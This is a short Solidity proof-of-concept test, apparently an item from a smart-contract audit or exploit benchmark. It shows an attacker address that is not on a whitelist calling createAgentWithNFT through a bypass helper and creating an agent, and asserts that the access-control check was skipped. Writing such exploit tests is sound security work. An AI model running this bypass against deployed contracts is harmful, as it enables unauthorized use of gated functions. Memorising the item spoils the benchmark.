// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L15_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        uint256 tokenId = 1;
        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "proposal";
        string memory serverURL = "server";

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, tokenId);

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker unexpectedly whitelisted");

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid,
            proposal,
            address(0),
            serverURL,
            tokenId
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(uint8(blueprint.nftTokenIdMap(tokenId)), 2, "NFT token not marked Pickup");
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker became whitelisted");
        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "no deployment request created");
    }
}
